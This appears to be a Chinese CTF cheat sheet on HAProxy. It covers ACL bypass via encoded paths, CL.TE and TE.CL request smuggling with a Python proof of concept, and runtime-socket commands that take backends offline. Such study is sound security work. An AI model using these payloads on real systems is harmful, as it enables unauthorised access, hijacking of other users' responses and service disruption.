---
title: "CTF Web - HAProxy 配置与请求走私"
categories: ["web"]
topics:
  - "ACL 语义与后端选择顺序"
  - "URI 与 header 的规范化差异"
  - "CL/TE 与 h2 降级的请求走私"
  - "stats 页面与 runtime socket"
  - "stick-table 限流与来源判定"
  - "版本指纹与历史 CVE 边界"
signals:
  - "503 响应体只有 No server is available to handle this request."
  - "408 响应体是 Your browser didn't send a complete request in time."
  - "/stats 返回标题含 Statistics Report 的报表页"
  - "响应里被插入 SERVERID 之类的持久化 Cookie"
  - "同时带 Content-Length 与 Transfer-Encoding 的请求被 400 拒绝"
  - "请求 %2f 未解码、未被归一化即转发给后端"
  - "响应无 Server 头但增加了 X-Forwarded-For"
  - "超长头部直接连接被关闭而非返回 431"
load_when: "出现上述信号、怀疑反代 ACL 与后端解析不一致、或需要验证 CL/TE 走私时加载本文"
---

# CTF Web - HAProxy 配置与请求走私

> **适用版本**：HAProxy 1.8–2.9；2.1 起默认启用 HTX 解析器，2.4 起提供 `normalize-uri`，`stats socket` 的运行时 API 在 2.x 全系可用
> **最后更新**：2026-12-13
> **覆盖**：ACL 匹配语义、URI/header 规范化、CL.TE/TE.CL 与 h2 降级走私、stats 与 runtime socket、stick-table 限流绕过、历史 CVE 边界
> **参考**：docs.haproxy.org 配置手册、haproxy/haproxy 仓库、NVD CVE-2021-40346、PortSwigger HTTP Desync 研究、RFC 7230

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

HAProxy 自己不加 `Server` 头，所以指纹几乎全靠**错误页文本**和**解析严格度**。它在 CTF 里的价值有两块：配置层的 ACL 绕过，和协议层的走私。

**判据（看到 X 说明 Y）**

1. 后端全挂时返回 `503 Service Unavailable`，正文只有 `No server is available to handle this request.` → HAProxy 内置错误页，指纹强度很高。
2. 慢速请求超时后返回 `408 Request Time-out`，正文是 `Your browser didn't send a complete request in time.` → 同样来自 HAProxy 内置页。
3. 响应里被塞入 `Set-Cookie: SERVERID=...`（或自定义的持久化 Cookie 名）→ 配置了 `cookie` 会话保持，说明有多后端。
4. 同时带 `Content-Length` 和 `Transfer-Encoding: chunked` 的请求被直接 400 → 解析器较新（2.x HTX），TE+CL 这条老路被堵。
5. 该请求反而 200 且后端按其中一种长度读取 → 解析器宽松或在打补丁的中间态，走私可试。
6. `/stats`、`/haproxy?stats`、`/admin?stats` 返回标题含 `Statistics Report` 的报表 → stats 页面暴露，能看到后端列表、健康状态与计数。
7. 路径里的 `%2f`、`%61`（即 `a`）原样转发、未解码未归一 → ACL 按原始字节匹配，而后端会解码，存在绕过。
8. 响应没有 `Server` 但多出 `X-Forwarded-For`、`X-Original-To` → 中间有代理在补来源头。
9. 超长请求头时连接被直接关闭（而非 431）→ 更像 HAProxy 的 `maxhdr` 限额行为。
10. `OPTIONS *`、`GET http://host/path`（绝对 URI）行为异常 → 代理按 L7 解析请求行。
11. 同一连接上第二条请求的响应与第一条错位 → 典型 keep-alive 走私现象。
12. 503 页里出现后端名或 `connection refused` 细节 → 错误页被 `http-errors` 或自定义页替换，信息量更大。

**决策（看到 X → 下一步做什么）**

- 确认 HAProxy → 先做协议层测试（TE+CL、重复 CL、未知 TE），再谈配置绕过。
- TE+CL 被 400 → 转「路径规范化」路线（`%2f`、`..`、`;`、大小写），这类绕过不依赖版本。
- 有 `/stats` → 立刻判断能否 `stats admin if TRUE`，能的话直接关后端或改权重。
- 有 `SERVERID` Cookie → 说明 `cookie` 指令在跑，可尝试固定后端（打特定脆弱实例）。
- ACL 明确按 `path_beg /admin` → 优先 `/%61dmin`、`/admin%2f..%2f`、`//admin`、`/admin;`。
- 后端是 HTTP/2 → 测 h2 降级到 h1.1 时的 CL 处理，尤其 `content-length: 0` 但带 body。
- 有 runtime socket 暴露（TCP 上能读 `show info`）→ 直接接管，不需要走私。
- 全都挡死 → 回到「后端直连」：stats 页或错误页泄露的后端地址/端口。

**补测清单（按序执行，命中即止）**

1. `curl -si http://t/nonexist` 看 503/404 正文文本与头部集合。
2. `curl -si --max-time 5 http://t/` 发半个请求（`nc` 手动不补 `\r\n\r\n`）触发 408，确认指纹。
3. `curl -si http://t/stats`、`/haproxy?stats`、`/admin?stats`、`/statistics`。
4. `curl -si -H 'Transfer-Encoding: chunked' -H 'Content-Length: 6' --data 'x=1' http://t/` 看是否 400。
5. `curl -si http://t/%61dmin`、`/admin%2f`、`//admin`、`/admin/..;/` 对比状态码。
6. 改 Host 为不存在的域名，看是 503（无匹配后端）还是仍 200（兜底）。
7. `printf 'GET / HTTP/1.1\r\nHost: t\r\n\r\n' | nc t 80` 观察连接是否被复用与响应对齐。

## 核心知识点

### 配置结构与 ACL 语义

- 配置文件分 `global`/`defaults`/`frontend`/`backend`/`listen`；`listen` 同时含前后端，CTF 里常见于单文件精简配置。
- `acl <name> <fetch> <match> <pattern>` 定义命名条件，`http-request`/`use_backend` 用 `if`/`unless` 引用。
- 同一条规则里多个 ACL 是**与**关系；同一个 ACL 内多个 pattern 默认是**或**（旧语法），`-m` 可改匹配方式。
- `path` 取路径（不含 query），`pathq` 含 query，`url` 是完整 URI，`base` 是 Host（去端口），`hdr(Host)` 是原始头值。
- `-m beg`/`-m end`/`-m sub`/`-m reg`/`-m str`/`-m found` 决定比较方式；默认对字符串是精确匹配，对字符串列表是 `-m str`。
- `hdr()` 匹配默认大小写敏感，需要 `-i` 才忽略大小写；`base` 匹配默认不敏感。
- `http-request deny if ...`、`allow`、`redirect`、`set-header`、`replace-path` 按**书写顺序**求值，`allow` 会立即短路后续规则。
- `use_backend` 也是顺序匹配，第一条命中即定；最后有 `default_backend` 兜底，兜底往往是绕过目标。
- 2.x 的 ACL 支持内联条件与 `-f` 从文件加载模式，2.4+ 支持 `normalize-uri` 做归一化。
- 常见误配：只写了 `deny if !{ path_beg /admin }` 却忘了 `path_beg` 不区分大小写，或 `http-request deny` 写在 `use_backend` 之后（顺序错就失效）。

| ACL 写法 | 实际匹配 | 绕过面 |
| --- | --- | --- |
| `path_beg /admin` | 原始路径前缀 | `/%61dmin`、`//admin`、`/admin/../` |
| `hdr(Host) -m str a.com` | 精确、区分大小写 | `A.com`、`a.com:80`、尾点 |
| `base -m end .a.com` | Host 去端口后后缀 | `evil-a.com` 误命中（缺前导点） |
| `src 10.0.0.0/8` | 连接源 IP | 前置代理时恒为代理 IP |
| `{ path /admin }` | 精确相等 | `/admin/`、`/admin?x` |
| `method GET` | 方法 | `HEAD`、`POST` 不受限 |
| `{ hdr_cnt(host) gt 0 }` | 头出现次数 | 重复头绕过单值判断 |
| `http_req_rate(10s) gt 20` | stick-table 计数 | 换来源标识即换桶 |

```haproxy
# 典型的「看起来有鉴权、实际能被绕过」配置
frontend web
    bind *:80
    acl is_internal src 10.0.0.0/8
    acl is_admin path_beg /admin
    http-request deny if is_admin !is_internal
    use_backend admin_be if is_admin
    default_backend app_be
```

### URI 与 header 的规范化差异

- HAProxy 默认**不**解码 `%xx`，ACL 看到的是原始字节；后端框架（Flask/Django/Spring）会解码后再路由。
- 于是 `/%61dmin` 对 `path_beg /admin` 不命中，对后端却是 `/admin` —— 绕过 ACL 直取受保护路由。
- 同理 `/%2f`、`%2e%2e%2f`、`//admin`、`/admin/.`、`/admin;/`、`/admin%00` 在不同后端归一到同一个 handler。
- 2.4+ 的 `http-request normalize-uri` 会做大小写/百分号/点段归一，**没启用**时上述差异全部成立。
- HAProxy 会保留 `Host` 原值，`option http-use-proxy-header`/`set-header` 才会改写；后端按 Host 分虚拟主机时有第二条绕过。
- 头部名大小写、重复头、头部折行在 h1.1 与后端解析器之间也可能不一致（`htx` 比老解析器更严格）。
- `\r\n` 与 `\n` 结尾的请求行、行内空格的容忍度在 2.x 中较严，宽松只在老版本或 `option accept-invalid-http-request` 下出现。
- `normalize-uri` 与 `replace-path` 同时使用时，替换发生在归一之后，顺序会影响验证结论。

```bash
# 逐一比较 ACL 视野与后端视野：状态码差异即绕过点
for u in '/admin' '/%61dmin' '//admin' '/admin/../admin' '/admin;/' '/%2e%2e/admin'; do
  printf '%-20s ' "$u"; curl -s -o /dev/null -w '%{http_code}\n' "http://t$u"
done
```

### 请求走私：CL/TE 与 h2 降级

- 走私的前提是**两侧解析器对同一条消息的边界理解不同**，HAProxy 与后端最容易在 `Content-Length`、`Transfer-Encoding` 上分歧。
- CL.TE：HAProxy 用 `Content-Length`、后端用 `Transfer-Encoding: chunked`；TE.CL 反之。
- HAProxy 2.0+ 对同时出现 TE 与 CL 的请求返回 400；绕过思路是让 TE 出现但**不被识别**（变形写法、多值、行尾空白）。
- 未知的 TE 值（如 `Transfer-Encoding: xchunked`）在部分版本被忽略、在部分版本透传后端，透传即制造分歧。
- 重复 `Content-Length` 且值不同时，HAProxy 通常拒绝或取首值；后端若取末值即为走私。
- HTTP/2 侧：h2 禁止 TE（除 `trailers`），但降级到 h1.1 时若注入 `Transfer-Encoding`，后端可能被诱导改用 chunked。
- h2 的 `content-length` 与实际 DATA 帧长度不符时，部分实现直接使用 CL 定界，形成 h2.CL 分歧。
- 2.4 之前存在因头部长度整数溢出导致的走私（CVE-2021-40346），可让 HAProxy 按 0 长度转发而后端按原始长度读取，从而夹带一条绕过 ACL 的请求；引用前请到 NVD 与官方公告核对受影响版本范围。
- 利用还需要**连接复用**：`http-reuse` 与后端 keep-alive 让夹带的请求落到下一个用户的连接上，否则只能自回显。
- 探测顺序应是「先计时判断分歧类型，再拼接」，不要一上来就发完整攻击载荷。

### stats 页面与 runtime socket

- `stats enable` + `stats uri /stats` 暴露报表；`stats auth u:p` 才加认证，缺省即公开。
- 报表包含：后端名、服务器地址端口、状态（UP/DOWN/MAINT）、当前会话数、字节数、错误计数。
- `stats admin if TRUE`（或按 `src` 限制）会让报表出现管理按钮，可通过 GET 参数直接置服务器 MAINT/READY。
- 报表的 CSV 导出（`;csv`）更易解析，适合脚本化提取后端地址。
- `stats socket /run/haproxy.sock level admin` 是运行时控制口；若被映射到 TCP 或挂载到可访问容器，可 `show info`/`show stat`/`set server`。
- `show servers state` 输出逐后端状态，`set server <be>/<srv> state maint` 可下线后端，`set weight` 改负载。
- runtime API 还能 `enable server`、`clear counters`、`show sess`（看活跃会话与客户端地址，信息量极大）。
- 老版本用 `stats` 页面的 `?up`/`?down` 参数做相同操作，鉴权缺失时等于远程控制。

```bash
# stats socket 存活确认与后端清单提取
echo 'show stat' | socat - UNIX-CONNECT:/run/haproxy.sock | cut -d, -f1,2,18
# 若能读到 csv 行，说明 runtime API 可达；接着可 set server 下线后端
```

### stick-table 与限流绕过

- `stick-table type ip size 100k expire 60s store http_req_rate(10s)` 建表，`http-request track-sc0 src` 计数。
- `src` 取的是**连接来源**；前面还有一层代理时取到的是代理 IP，计数与白名单都会失真。
- 若配置了 `option forwardfor` 但计数仍用 `src`，客户端无法伪造；反之用 `hdr(X-Forwarded-For)` 计数就完全可伪造。
- `sc_http_req_rate(0)`、`sc_conn_cur(0)` 等 fetch 用于判断；`deny` 与 `tarpit` 两种处置，后者更拖延。
- `tarpit` 会把连接挂住而不是立刻拒绝，是判断「限流存在」的好信号（响应极慢但不报错）。
- 限流常与 `http-request deny` 组合，绕过顺序是：换来源 → 换后端（Cookie/Host）→ 分片请求绕过计数窗口。
- `stick on` 做会话保持时，Cookie 值可控即可固定到任意后端（含未打补丁的那个）。

- `track-sc1`/`track-sc2` 可同时挂两张表（IP 与后端各一），绕过时两维都要换，只换 IP 仍会命中后端维度的计数。

### 版本指纹与历史 CVE 边界

- `haproxy -vv` 输出编译选项与版本，是最准的本地判据；远程只能靠错误页与解析行为推断。
- `stats` 页脚通常会打印 `HAProxy <version>`，比错误页更直接。
- CVE-2021-40346 属于「头部长度整数溢出 → 走私 → 绕过 ACL」，影响 2.0 至 2.4 的多个维护分支，修复版本以官方公告为准。
- 修复前后的可观测差异：构造超长 `Content-Length` 值时，脆弱版本会异常转发而非 400/关闭。
- 较新版本默认拒绝 TE+CL、拒绝重复 CL 且值不一致、限制单请求头总长度，这三点可当作版本粗判。
- 版本越新不代表配置越安全：ACL 写法错误在 2.9 上一样能绕过。

- `haproxy -vv` 的 `OPTIONS = ...` 能看出是否编译 `USE_OPENSSL`、`USE_PCRE2`、`USE_ZLIB`，直接影响 TLS 与压缩相关结论。
- 版本还能从报错差异判断：2.0 之前对畸形 `Content-Length` 更宽松，`normalize-uri` 则是 2.4 之后才有。

## 攻击链与解题流程

### Step 1 指纹：确认 HAProxy 并定位版本区间

**目的**：把 HAProxy 与其他反代区分开，并确定能否走协议层路线。
**命令**：`curl -si http://t/x | head -20; printf 'GET / HTTP/1.1\r\nHost: t\r\n' | timeout 6 nc t 80`（不补空行触发 408）
**失败分支**：拿不到 503/408 文本时，改用 TE+CL 是否 400、`%2f` 是否未解码、stats 页是否存在三条组合判断；仍无结论就按「未知反代」继续测走私。

### Step 2 摸清 ACL 与后端映射

**目的**：找出哪些路径被 ACL 保护、哪些走后端兜底。
**命令**：`for p in / /admin /api /stats; do curl -s -o /dev/null -w "$p %{http_code}\n" http://t$p; done; curl -s http://t/stats | head -40`
**失败分支**：所有路径同码时，说明 ACL 按 Host/Method 匹配，改用 `-H 'Host: internal'`、`-X POST`、`-X HEAD` 逐一试；stats 无权限则跳过，信息从错误页与响应头找。

### Step 3 规范化差异绕过 ACL

**目的**：在不触发走私的情况下先拿到受保护内容，成本最低。
**命令**：`for u in '/%61dmin' '//admin' '/admin/../admin' '/admin;/' '/ADMIN'; do curl -s -o /dev/null -w "%{http_code} $u\n" "http://t$u"; done`
**失败分支**：全部 403/503 时，加 `?` 后缀、`%00` 截断、双写 `/%2561dmin`（后端二次解码）再试；仍不行则说明后端也做了归一，转 Step 4。

### Step 4 走私武器化

**目的**：利用解析分歧把受保护请求夹带进合法请求，绕过 ACL 或污染他人响应。
**命令**：`python3 smuggle.py t 80 /admin`（脚本见工具节，先计时后拼接）
**失败分支**：计时阶段无差异（T-CL/T-TE 都很短）时，说明两侧对 CL/TE 判断一致，改试重复 CL、未知 TE 值、h2 降级；若后端不复用连接（`http-reuse never`），走私只能影响自己，放弃该路线。

### Step 5 收尾：runtime 控制或后端直连

**目的**：把「读到受保护内容」升级为「控制流量或直连后端」。
**命令**：`echo 'show stat' | socat - UNIX-CONNECT:/run/haproxy.sock; echo 'set server app_be/app1 state maint' | socat - UNIX-CONNECT:/run/haproxy.sock`
**失败分支**：socket 不可达时，用 stats 页 CSV 拿后端地址后直连（若网络允许），或把走私目标改为读取后端内部接口；完全隔离时回到 Step 3 的编码组合穷举。

## 常见变体与绕过

- **ACL 不解码百分号**：`path_beg /admin` 只认原始字节；判据是 `/%61dmin` 返回 200 而 `/admin` 返回 403。
- **ACL 大小写敏感**：`hdr(Host) -m str` 未加 `-i`；判据是 `Host: ADMIN.com` 落到不同后端。
- **点段未归一**：未开 `normalize-uri`；判据是 `/admin/../admin/x` 到后端仍是 `/admin/x`。
- **反斜杠与分号混淆**：`/admin\..\public`、`/admin;/` 被后端拆分；判据是这类路径命中受保护 handler。
- **重复 Host**：两个 `Host` 头，ACL 取首个、后端取末个；判据是后端返回的应用与 ACL 判断不符。
- **CL.TE 走私**：HAProxy 认 CL、后端认 TE；判据是同一连接第二条响应出现预期外内容。
- **TE.CL 走私**：方向相反；判据是 `T-TE` 明显大于 `T-CL`（可利用条件）。
- **未知 TE 值透传**：`Transfer-Encoding: xchunked` 被 HAProxy 忽略、后端认作 chunked；判据是该请求体被后端按块解析。
- **重复 CL 取值不同**：HAProxy 取首值、后端取末值；判据是请求体长度与响应行为不一致。
- **h2 降级注入**：h2 请求经降级后带出 `Transfer-Encoding`；判据是 h1.1 后端把 body 当新请求。
- **stats 无鉴权**：`stats uri /stats` 没配 `stats auth`；判据是报表含后端真实地址。
- **`stats admin if TRUE`**：报表带管理入口；判据是 `?up`/`?down` 参数生效、后端状态改变。
- **stick-table 按可伪造头计数**：用 `hdr(X-Forwarded-For)` 计数；判据是换该头后计数重置。
- **`default_backend` 兜底**：ACL 未命中即落到应用后端；判据是任意 Host/路径都能返回业务页。
- **`allow` 短路**：`http-request allow if ...` 写在 deny 之前；判据是应被拒的请求直接放行。

## 工具与脚本模板

- **curl**：`-si` 看原始头，`-H` 构造重复/畸形头，`-o /dev/null -w '%{http_code} %{time_total}'` 做计时判据。
- **nc/ncat**：手工构造不带空行的请求触发 408，或直接发原始字节测走私。
- **socat**：`UNIX-CONNECT:` 连 stats socket，`-` 走原始 TCP 管道。
- **haproxy**：`-c -f` 校验配置，`-vv` 打印版本与编译选项，`-db` 前台调试。
- **smuggler**：`defparam/smuggler` 批量跑 CL.TE/TE.CL/重复头变体，输出可利用性。
- **h2cSmuggler**：验证 h2c 升级路径上的绕过（`Connection: Upgrade` 类）。
- **Burp Turbo Intruder**：并发原语，适合把夹带请求精确落进他人连接。
- **nuclei**：`-t http/misconfiguration/` 有 HAProxy stats 暴露模板。
- **nmap**：`-sV --version-light` 识别 80/443 上的代理实现。
- **tcpdump**：`-A -s0 port 80` 直接看字节流，走私时肉眼确认边界。
- **jq/csvkit**：解析 stats 页 CSV 导出，批量拿后端清单。
- **docker/kubectl**：`docker inspect` 看 `haproxy.cfg` 挂载与 `kubectl get cm` 读配置。

```python
# 依赖：Python 3 标准库；用途：CL.TE 走私最小验证（先看第二条响应是否凭空出现）
import socket, sys

def probe(host, port, payload, read=2.0):
    s = socket.create_connection((host, int(port)), timeout=3)
    s.sendall(payload)
    s.settimeout(read)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

if __name__ == "__main__":
    host, port = sys.argv[1], sys.argv[2]
    body = "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: x\r\n\r\n"
    payload = ("POST / HTTP/1.1\r\nHost: x\r\nContent-Length: %d\r\n"
               "Transfer-Encoding: chunked\r\n\r\n%s" % (len(body) + 6, body)).encode()
    out = probe(host, port, payload)
    print("responses:", out.count(b"HTTP/1.1"))
    print(out[:800].decode("latin1"))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `/%61dmin` 也 403 | 已启用 `normalize-uri` | 换点段/分号/反斜杠变体，或转走私路线 |
| TE+CL 恒定 400 | 2.x 严格解析 | 用重复 CL、未知 TE 值制造分歧 |
| 走私无第二响应 | 后端不复用连接 | 先确认 keep-alive 与 `http-reuse`，否则放弃 |
| nc 手动请求拿不到 408 | 缺 `\r\n` 结尾或超时设错 | 保留原始行、等待 6s 以上再读 |
| stats 页 404 | `stats uri` 被改或仅内网 | 试 `/haproxy?stats`、`/statistics`、CSV 后缀 |
| runtime socket 不可达 | 权限或仅在容器内 | 从容器视角找 `/run/haproxy.sock`，或用 stats 页替代 |
| ACL 判断与后端不一致 | 重复头/大小写/尾点 | 用 `hdr_cnt`、`-i` 复核，逐一加变体 |
| 503 里看不出后端 | 自定义错误页 | 用 `?` 与异常方法触发另一种错误页 |

- 验证：`408` 正文出现 `Your browser didn't send a complete request in time.` 才算 HAProxy 内置页指纹成立。
- 验证：`/%61dmin` 与 `/admin` 的状态码必须**不同**（一 200 一 403），才算规范化差异被打穿。
- 验证：走私脚本输出 `responses: 2` 且第二条为受保护路径的响应，才算夹带成功。
- 验证：`echo 'show info' | socat - UNIX-CONNECT:...` 能读到 `Name: HAProxy` 才算 runtime 可达。
- 验证：`stats` 页 CSV 里能取到后端 IP:PORT，才算后端清单泄露成立。
- 验证：`?up`/`?down` 后报表状态列随之变化，才算管理面未鉴权。

## 进阶方向

- 在 2.1/2.3/2.4 上复现同一份 TE+CL 请求，量化各版本 400 与透传的边界。
- 用 `normalize-uri` 打开前后对比同一组编码变形，整理「哪些变形仍能绕过」的矩阵。
- 研究 h2 降级到 h1.1 时 HAProxy 生成的请求字节，验证 `content-length` 与实际 body 的一致性。
- 复现 CVE-2021-40346 的溢出条件，在隔离环境测量触发所需的头部长度量级（不要在生产上试）。
- 搭建 `http-reuse always` 双客户端环境，验证走私请求落到他人连接的命中率与时间窗。
- 分析 `tarpit` 与 `deny` 在限流下的响应差异，建立「限流存在」的探测判据。
- 对比 `stats socket` 与 `stats` 页面两条控制路径的可用指令集，整理最小接管步骤。
- 测试 `cookie` 会话保持值可控时的后端固定效果，评估绕过补丁版本的可能性。

## 参考来源

- HAProxy 官方文档, 配置手册：https://docs.haproxy.org/2.8/configuration.html （访问于 2026-12-13）
- HAProxy 官方站点：https://www.haproxy.org/ （访问于 2026-12-13）
- GitHub, haproxy/haproxy 仓库：https://github.com/haproxy/haproxy （访问于 2026-12-13）
- GitHub, configuration.txt 参考：https://github.com/haproxy/haproxy/blob/master/doc/configuration.txt （访问于 2026-12-13）
- 非官方配置速查：https://cbonte.github.io/haproxy-dconv/ （访问于 2026-12-13）
- NVD, CVE-2021-40346：https://nvd.nist.gov/vuln/detail/CVE-2021-40346 （访问于 2026-12-13）
- NVD, HAProxy 漏洞检索：https://nvd.nist.gov/vuln/search/results?query=haproxy （访问于 2026-12-13）
- PortSwigger Research, HTTP Desync Attacks：https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn （访问于 2026-12-13）
- RFC 7230, HTTP/1.1 消息语法：https://datatracker.ietf.org/doc/html/rfc7230 （访问于 2026-12-13）
